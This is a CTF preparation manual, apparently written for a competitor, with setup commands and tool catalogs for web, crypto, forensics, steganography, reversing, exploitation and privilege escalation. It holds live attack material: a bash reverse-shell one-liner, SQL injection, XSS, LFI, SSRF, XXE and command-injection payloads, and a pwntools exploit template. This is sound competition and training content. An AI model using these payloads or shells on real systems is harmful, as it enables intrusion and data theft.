# CTF Field Manual (Offline Edition) — Kali + Omarchy/Arch

> No-AI, restricted-internet CTF prep. Tool catalog folded in from **zardus/awesome-ctf**.
> Stage everything in **Section 0 tonight**, with internet. Scripts: `setup.sh` (installer),
> `recon.sh` (web recon). HTML version: `ctf-toolkit.html` (searchable, works offline).
>
> **Install badges:** `apt`=Kali/Debian · `pac`=Arch repo · `AUR`=yay/paru ·
> `pip`/`go`/`gem` = cross-distro · `git`=clone · `GUI` · `web`=browser/offline-html.

---

## How this kit works

| File | What it is | When |
|---|---|---|
| `setup.sh` | Cross-distro installer. Detects `apt` vs `pacman`, installs the arsenal, pip/go/gem tools, clones offline refs, updates nuclei templates. On Arch it can enable BlackArch. | **Tonight, online** |
| `ctf-toolkit.html` | Searchable arsenal + cheats, 100% offline. Target box fills your IP/URL into every command. | 2nd screen during CTF |
| `server.py` | Optional stdlib runner: serves the page + makes its **▶ Run** buttons execute the scripts live. | For 1-click runs |
| `recon.sh` | Automated recon chain for a host/URL. | Per web challenge / box |
| `triage.sh` | Automated first-pass for a file/dir (forensics + stego openers). | Per file challenge |

```bash
chmod +x setup.sh recon.sh triage.sh server.py
./setup.sh                      # auto-detects your package manager
./recon.sh http://10.10.11.23   # at the CTF, per target
./triage.sh suspicious.png      # forensics/stego file
./server.py                     # or: open the printed URL, click ▶ recon / ▶ triage
```

**`recon.sh` pipeline:** subfinder (domains only) → nmap → httpx/whatweb →
ffuf/ferox/gobuster → katana (harvests params) → nuclei → sqlmap (on harvested params) →
nikto. Missing tools are skipped, not fatal. Output lands in `recon-<host>/`; read
`00-summary.txt` first. **`triage.sh`:** file → exiftool → strings → binwalk → foremost →
zsteg/steghide, grepping everything for flags. Output in `triage-<name>/`.

---

## 0. Setup (do tonight, with internet)

### Kali / Debian (`apt`)
```bash
sudo apt update && sudo apt install -y \
  nmap ffuf gobuster feroxbuster nikto whatweb sqlmap seclists wordlists \
  exiftool binwalk foremost steghide john hashcat hydra gdb radare2 \
  ltrace strace wireshark python3-pip golang-go ruby git jq xxd
sudo gem install zsteg
pip install pwntools ropper
```

### Omarchy / Arch (`pacman` + AUR)
```bash
# repo
sudo pacman -S --needed nmap sqlmap binwalk foremost john hashcat gdb \
  radare2 strace wireshark-qt python-pip go ruby git jq perl-image-exiftool
# AUR (needs yay or paru)
yay -S ffuf gobuster feroxbuster nikto whatweb steghide stegseek hydra seclists ropper
# long tail → enable BlackArch (2800+ tools via pacman)
curl -O https://blackarch.org/strap.sh && sudo bash strap.sh && sudo pacman -Syu
```

### Distro-proof (identical on both) — `pip` / `go` / `gem`
```bash
pip install pwntools ropper hashid
gem install zsteg
go install github.com/projectdiscovery/httpx/cmd/httpx@latest
go install github.com/projectdiscovery/katana/cmd/katana@latest
go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest
export PATH="$PATH:$(go env GOPATH)/bin"
```

### Update what phones home (critical — useless if not staged)
```bash
nuclei -update-templates       # MUST be online
searchsploit -u                # offline exploit-db
sudo updatedb                  # locate works
gunzip /usr/share/wordlists/rockyou.txt.gz
```

### Offline reference stash
```bash
mkdir ~/ctf-refs && cd ~/ctf-refs
git clone --depth 1 https://github.com/swisskyrepo/PayloadsAllTheThings
git clone --depth 1 https://github.com/carlospolop/PEASS-ng        # linpeas/winpeas
git clone --depth 1 https://github.com/GTFOBins/GTFOBins.github.io
git clone --depth 1 https://github.com/RsaCtfTool/RsaCtfTool
git clone --depth 1 https://github.com/danielmiessler/SecLists
# + CyberChef standalone .html from github.com/gchq/CyberChef/releases (offline crypto)
```

**Sanity test:** `./recon.sh http://scanme.nmap.org -q` — confirm no "tool not installed"
warnings for what you need. (`scanme.nmap.org` is explicitly OK to scan.)

---

## 1. Methodology

1. **Enumerate harder than feels reasonable** — most solves are "didn't look there yet".
2. **Read everything** — HTML comments, robots.txt, JS, headers, cookies, 404s, metadata.
3. **Timebox** — stuck 30 min? note it, switch category, return.
4. **Flag is a grep target** — `flag{} ctf{} picoCTF{}`.
5. **Everything is encoded until proven encrypted** — base64/hex/rot first.
6. **Keep per-challenge notes** — tried, hints, creds.

---

## 2. WEB

### Arsenal
| Tool | Does | Get |
|---|---|---|
| **BurpSuite** | intercepting proxy — Repeater/Intruder/Decoder. Main web tool. | apt / AUR / GUI |
| **OWASP ZAP** | open-source proxy + active scanner | apt / AUR / GUI |
| **ffuf / wfuzz** | content & parameter fuzzing | apt / AUR |
| **gobuster / dirsearch / feroxbuster** | dir & vhost brute (ferox recurses) | apt / AUR |
| **katana / hakrawler** | crawl, pull endpoints from JS | go |
| **nuclei** | template scanner (CVEs, exposures, misconfigs) | go |
| **whatweb / httpx** | tech fingerprint | apt / go |
| **sqlmap** | automated SQLi + dump | apt / pac |
| **commix** | automated command injection | apt / AUR |
| **XSSer** | automated XSS | apt / AUR |

### Recon commands (automated by `recon.sh`)
```bash
whatweb http://target ; curl -skI http://target
curl -sk http://target/robots.txt
ffuf -u http://target/FUZZ -w raft-medium-directories.txt -ac -mc 200,301,302,401,403
ffuf -u http://target/FUZZ -w raft-medium-files.txt -e .php,.txt,.bak,.zip,.old -ac
katana -u http://target -d 3 -jc
nuclei -u http://target -severity medium,high,critical
# vhost fuzz (add host to /etc/hosts first):
ffuf -u http://target -H "Host: FUZZ.target.htb" -w subdomains-top1million-5000.txt -fs <baseline>
```

### Look for first
`/admin /login /dev /backup /.git /.env /api /phpinfo.php /server-status`
```bash
pip install git-dumper ; git-dumper http://target/.git/ out/   # .git exposed
# also: .js.map, .bak/.old/~ copies, .DS_Store
```

### SQL Injection
```bash
' OR '1'='1'-- -     admin'-- -     ' OR 1=1#     # auth bypass
sqlmap -u "http://target/item?id=1" --batch --dbs
sqlmap -u "..." -D db --tables ; sqlmap -u "..." -D db -T users --dump
sqlmap -r request.txt --batch --level=3 --risk=2
' UNION SELECT null,version(),database(),user(),5-- -           # manual UNION
```

### Bug payload starters (full lists → PayloadsAllTheThings)
| Bug | Try |
|---|---|
| XSS | `<script>alert(1)</script>` · `"><img src=x onerror=alert(1)>` · `<svg onload=alert(1)>` |
| LFI | `?file=../../../../etc/passwd` · `php://filter/convert.base64-encode/resource=index.php` |
| Cmd inj | `; id` · `| id` · `` `id` `` · `$(id)` · `%0a id` |
| SSTI | `{{7*7}}` → 49? `{{config}}` · `{{''.__class__...}}` |
| SSRF | `?url=http://127.0.0.1` · `http://169.254.169.254/` |
| IDOR | change `id=1`→`2` in URL/body/cookie |
| XXE | `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>` → `&e;` |
| JWT | `alg:none` · weak secret (`john`) · RS256→HS256 |

---

## 3. CRYPTO

### Arsenal
| Tool | Does | Get |
|---|---|---|
| **CyberChef** | offline encode/decode/crypto; "Magic" auto-detects | web |
| **RsaCtfTool** | throws every RSA attack at a weak key | git |
| **FeatherDuster** | automated analysis of unknown classical crypto | git |
| **XORTool** | guesses XOR key length & key | pip |
| **yafu / msieve / factordb** | integer factorization (n → p,q) | AUR / web |
| **quipqiup** | substitution-cipher solver | web |
| **SageMath / z3** | lattice, constraint solving | apt / pip |
| **hashcat / John** | crack hashes (GPU / CPU) | apt / pac |
| **pkcrack** | ZIP known-plaintext attack | AUR |

### Identify first
```bash
echo "SGVsbG8=" | base64 -d
echo "48656c6c6f" | xxd -r -p
echo "Uryyb" | tr 'A-Za-z' 'N-ZA-Mn-za-m'    # ROT13
```
`=` pad→Base64 · `0-9a-f`→Hex · 32/40/64 chars→MD5/SHA1/SHA256 · `n e c`→RSA

### Cracking hashes
```bash
hashid '<hash>'
john --wordlist=rockyou.txt hashes.txt
hashcat -m 0 hash rockyou.txt    # 0=MD5 100=SHA1 1400=SHA256 1800=sha512crypt 3200=bcrypt
```

### RSA
```bash
python3 RsaCtfTool.py --publickey key.pub --uncipher cipher
python3 RsaCtfTool.py -n <n> -e <e> --uncipher <c> --private
# have p,q:
python3 -c "from Crypto.Util.number import long_to_bytes,inverse as I; \
d=I(e,(p-1)*(q-1)); print(long_to_bytes(pow(c,d,n)))"
```
Small `e=3`→cube root. Close primes→factor (yafu). Shared modulus / Wiener → RsaCtfTool.

---

## 4. FORENSICS

### Arsenal
| Tool | Does | Get |
|---|---|---|
| **Wireshark / tshark** | packet analysis; Follow Stream, Export Objects | apt / pac |
| **Volatility / Rekall** | memory-dump forensics | apt / pip |
| **binwalk** | find/extract embedded files & firmware | apt / pac |
| **foremost / scalpel** | carve files by signature | apt / AUR |
| **bulk_extractor** | pull emails/URLs/cards from raw data | apt / AUR |
| **exiftool** | metadata (GPS, author, comments) | apt / pac |
| **Autopsy / Sleuthkit** | disk-image forensics (fls, icat) | apt / AUR |
| **testdisk / photorec** | recover deleted files/partitions | apt / pac |
| **Aircrack-ng** | WiFi/WPA handshake cracking | apt / pac |
| **pdfid / peepdf / pdf-parser** | dissect odd PDFs | apt / AUR |

### Opening moves (always)
```bash
file mystery               # START HERE
exiftool image.jpg
strings -n 8 file | less    # -e l = UTF-16
binwalk file ; binwalk -e file
foremost -i disk.img -o out/
```

### Magic bytes (fix corrupted headers in a hex editor)
PNG `89 50 4E 47 0D 0A 1A 0A` · JPG `FF D8 FF` · GIF `47 49 46 38` ·
PDF `25 50 44 46` · ZIP/docx `50 4B 03 04` · ELF `7F 45 4C 46`

### PCAP / Memory
```bash
tshark -r cap.pcap -Y http.request -T fields -e http.host -e http.request.uri
tshark -r cap.pcap -z follow,tcp,ascii,0
vol.py -f mem.raw imageinfo
vol.py -f mem.raw --profile=<P> pslist
vol.py -f mem.raw --profile=<P> filescan | grep -i flag
```

---

## 5. STEGANOGRAPHY

### Arsenal
| Tool | Does | Get |
|---|---|---|
| **zsteg** | PNG/BMP LSB stego — hugely common | gem |
| **steghide** | hide/extract JPG/WAV/BMP (passphrase) | apt / AUR |
| **stegseek** | brute steghide pass vs rockyou (fast) | AUR / git |
| **Stegsolve** | GUI bit-plane / channel / XOR browser | git / GUI |
| **outguess** | alternative JPEG stego | apt / AUR |
| **aperisolve** | runs zsteg+steghide+binwalk+planes at once | web / git |
| **Sonic Visualiser / Audacity** | audio spectrogram | apt / GUI |
| **stegsnow** | whitespace / zero-width text stego | apt / AUR |

```bash
file img ; exiftool img ; strings img    # obvious 3
binwalk img                              # appended archive? (common)
steghide extract -sf image.jpg           # try blank pass
zsteg -a image.png                       # all LSB methods
stegseek image.jpg rockyou.txt           # brute pass
stegsolve                                # GUI bit-planes
```
**Audio:** open in Sonic Visualiser → add a **spectrogram** layer (flags drawn in the spectrum).

---

## 6. REVERSE ENGINEERING

### Arsenal
| Tool | Does | Get |
|---|---|---|
| **Ghidra** | free decompiler → C. Primary tool. | apt / AUR / GUI |
| **IDA Free / Binary Ninja** | disassembler/decompiler | GUI |
| **radare2 / rizin + Cutter** | CLI + GUI reverse platform | apt / pac |
| **gdb + pwndbg/gef/peda** | dynamic debugging w/ CTF plugins | apt / pac |
| **angr** | symbolic execution — auto-solves checks | pip |
| **Frida** | runtime hooking (incl. mobile) | pip |
| **apktool / jadx** | Android APK → smali/Java | apt / AUR |
| **dnSpy / ILSpy** | .NET → C# source | GUI |
| **jd-gui / procyon** | Java .jar → source | apt / AUR |
| **uncompyle6 / decompyle3** | Python .pyc → source; `pyinstxtractor` for EXE | pip |
| **z3** | constraint solver for keygen checks | pip |
| **upx** | unpack UPX (`upx -d`) | apt / pac |

```bash
file bin ; strings -n 6 bin     # often leaks it
./bin ; ltrace ./bin            # strcmp leaks comparisons!
r2 -A bin                       # afl ; pdf @ main ; s main; VV
# auto-solve an input check with angr: find=success addr, avoid=fail addr
```

---

## 7. BINARY EXPLOITATION (pwn)

### Arsenal
| Tool | Does | Get |
|---|---|---|
| **pwntools** | Python exploit framework — the standard | pip |
| **pwndbg / gef / peda** | gdb plugins for exploitation | git |
| **ROPgadget / Ropper** | find ROP gadgets | pip |
| **one_gadget** | single-shot `execve("/bin/sh")` in libc | gem |
| **checksec** | show RELRO/Canary/NX/PIE | apt / pip |
| **libc-database** | ID libc from a leak, get offsets | git |
| **Metasploit** | exploit a found CVE/service (not web recon) | apt / AUR |

```bash
file bin ; checksec --file=bin ; strings bin | grep -i flag
```
```python
from pwn import *
elf = context.binary = ELF('./bin')
p = remote('host', 1337)                   # or process('./bin')
offset = cyclic_find(0x6161616c)           # from gdb crash
payload = flat({offset: elf.sym['win']})   # ret2win
p.sendline(payload); p.interactive()
```
Overflow → ret2win · Format str `%p`/`%n` · ret2libc → `system("/bin/sh")` · ROP → `ROPgadget --binary bin`

---

## 8. PRIVILEGE ESCALATION

### Arsenal
| Tool | Does | Get |
|---|---|---|
| **linpeas / winpeas** (PEASS-ng) | auto-enumerate privesc vectors, colour-coded | git |
| **GTFOBins** | any SUID/sudo binary → the exact escape | web / git |
| **pspy** | watch processes/cron without root | git |
| **LinEnum** | classic linux enum | git |
| **searchsploit** | offline exploit-db (kernel & service) | apt / AUR |

```bash
id ; sudo -l                             # #1 quick win → GTFOBins
./linpeas.sh                             # read RED/YELLOW
find / -perm -4000 -type f 2>/dev/null   # SUID → GTFOBins each
getcap -r / 2>/dev/null
uname -a                                 # → searchsploit linux kernel <ver>
# Windows: whoami /priv (SeImpersonate→Potato) ; winpeas.exe
# stabilize shell:
python3 -c 'import pty;pty.spawn("/bin/bash")'   # Ctrl-Z; stty raw -echo; fg; export TERM=xterm
```

---

## 9. MISC / QUICK REF

```bash
# reverse shell (listener: nc -lvnp 4444)
bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
# grep for flag
grep -rniE 'flag\{|ctf\{|picoctf\{' . 2>/dev/null
# file transfer
python3 -m http.server 8000      # then wget http://YOUR_IP:8000/file
```
**Encoding try-order:** base64 → hex → URL → ROT13/47 → base32 → binary → decimal →
base58/85 → Morse → brainfuck. (CyberChef "Magic" automates it offline.)

---

## 10. PRACTICE GROUNDS (from awesome-ctf)

| Site | Best for |
|---|---|
| **picoCTF** | beginner, all categories, always-on |
| **OverTheWire** (Bandit→) | linux + fundamentals |
| **HackTheBox / TryHackMe** | realistic boxes, web + privesc |
| **pwnable.kr / pwnable.tw** | binary exploitation |
| **Reversing.kr / crackmes.one** | reverse engineering |
| **CryptoHack** | modern crypto |
| **Root-Me** | huge mixed challenge bank |
| **VulnHub** | downloadable vulnerable VMs — **offline practice** |

> Internet blocked at the venue? Download a couple of **VulnHub** VMs tonight — they run
> fully offline in VirtualBox for last-minute warmup.

---

## Notes / corrections on your original plan
- Your `ffuf → katana → sqlmap + nuclei` chain is solid — that's exactly `recon.sh`.
- **nuclei** = the template engine (CVEs/misconfigs). **Metasploit** is *not* a web-template
  scanner — it's for exploiting a found service/CVE. Keep it for the exploit step.
- "Lion piece template" → read as "more nuclei templates" (`nuclei -update-templates`).
  If you meant a specific tool, name it and it gets slotted in.
- This catalog mirrors **zardus/awesome-ctf**. To re-sync the exact live repo, link your
  GitHub account to the session and ask again.
